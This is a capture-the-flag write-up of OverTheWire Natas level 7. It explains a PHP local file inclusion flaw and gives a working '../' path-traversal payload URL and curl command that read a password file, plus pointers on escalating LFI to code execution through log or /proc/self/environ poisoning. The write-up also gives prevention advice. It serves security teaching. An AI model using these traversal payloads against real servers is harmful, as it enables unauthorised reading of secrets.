# Natas 7

## Objective

Extract the password for `natas8` from a page that loads content dynamically via a `page` query parameter.

---

## Vulnerability Category

**Local File Inclusion (LFI)**

---

## Recon Process

**Browser observations**

- Page mentions home is `/etc/natas_webpass/natas8` — a deliberate hint about filesystem layout.
- A **`page`** parameter selects which file to include (e.g., `?page=home`).

**Source code analysis**

```php
$file = $_GET['page'];
include("/var/www/natas/natas7/" . $file);
```

User input is concatenated into an include path with a fixed prefix but no strict allowlist.

**Hypothesis**

Path traversal sequences (`../`) can escape the intended directory and include arbitrary readable files — specifically the password file hinted on the page.

---

## Vulnerability Analysis

**Local File Inclusion** occurs when user-controlled data is passed to `include()`, `require()`, or similar functions. Attackers read local files (passwd, configs, application secrets) or, with log poisoning, achieve RCE.

**Developer mistake:** Concatenating user input into filesystem paths without normalization and allowlisting.

**OWASP mapping:** **A03:2021 – Injection**

---

## Step-by-Step Solution

### Browser

```
http://natas7.natas.labs.overthewire.org/index.php?page=../../../../../../../etc/natas_webpass/natas8
```

### cURL

```bash
curl -s -u natas7:YOUR_PASS \
  "http://natas7.natas.labs.overthewire.org/index.php?page=../../../../../../../etc/natas_webpass/natas8"
```

Adjust the number of `../` segments as needed — enough to traverse from `/var/www/natas/natas7/` to filesystem root.

### Payload breakdown

| Component | Purpose |
|-----------|---------|
| `../../../../` | Walk up directory tree |
| `etc/natas_webpass/natas8` | Target password file |

---

## Explanation

PHP resolves `../` in include paths relative to the current working directory and prefix. Once traversal reaches `/`, additional `../` are harmless. The server reads the password file and renders its contents in the HTTP response — proving arbitrary file read.

```mermaid
flowchart LR
    A[page=../../../secret] --> B[PHP include]
    B --> C[Filesystem read]
    C --> D[File contents in HTTP response]
```

---

## Prevention

```php
// Allowlist approach
$allowed = ['home', 'about'];
$page = $_GET['page'];
if (!in_array($page, $allowed, true)) {
    die('Invalid page');
}
include("/var/www/pages/$page.php");
```

- Never pass raw user input to include paths.
- Use **`realpath()`** and verify the resolved path stays within an allowed base directory.
- Prefer routing frameworks that map URLs to controllers, not filesystem paths.

**OWASP:** Treat all user input as untrusted; use indirect object references with server-side mapping.

---

## Skills Practiced

- ✔ Local File Inclusion
- ✔ Directory traversal
- ✔ PHP include mechanics
- ✔ Payload crafting

---

## Real World Scenario

LFI in PDF generators, template engines, and legacy PHP apps remains prevalent. Chaining LFI with `/proc/self/environ` or log files can escalate to RCE — a common critical finding in pentest reports.

**Example:** `?template=../../../../windows/win.ini` confirmed LFI in a Java servlet that passed input to `FileReader` without validation.

---

## References

- [OWASP — File Inclusion](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion)
- [PortSwigger — File path traversal](https://portswigger.net/web-security/file-path-traversal)
- [OverTheWire Natas](https://overthewire.org/wargames/natas/)
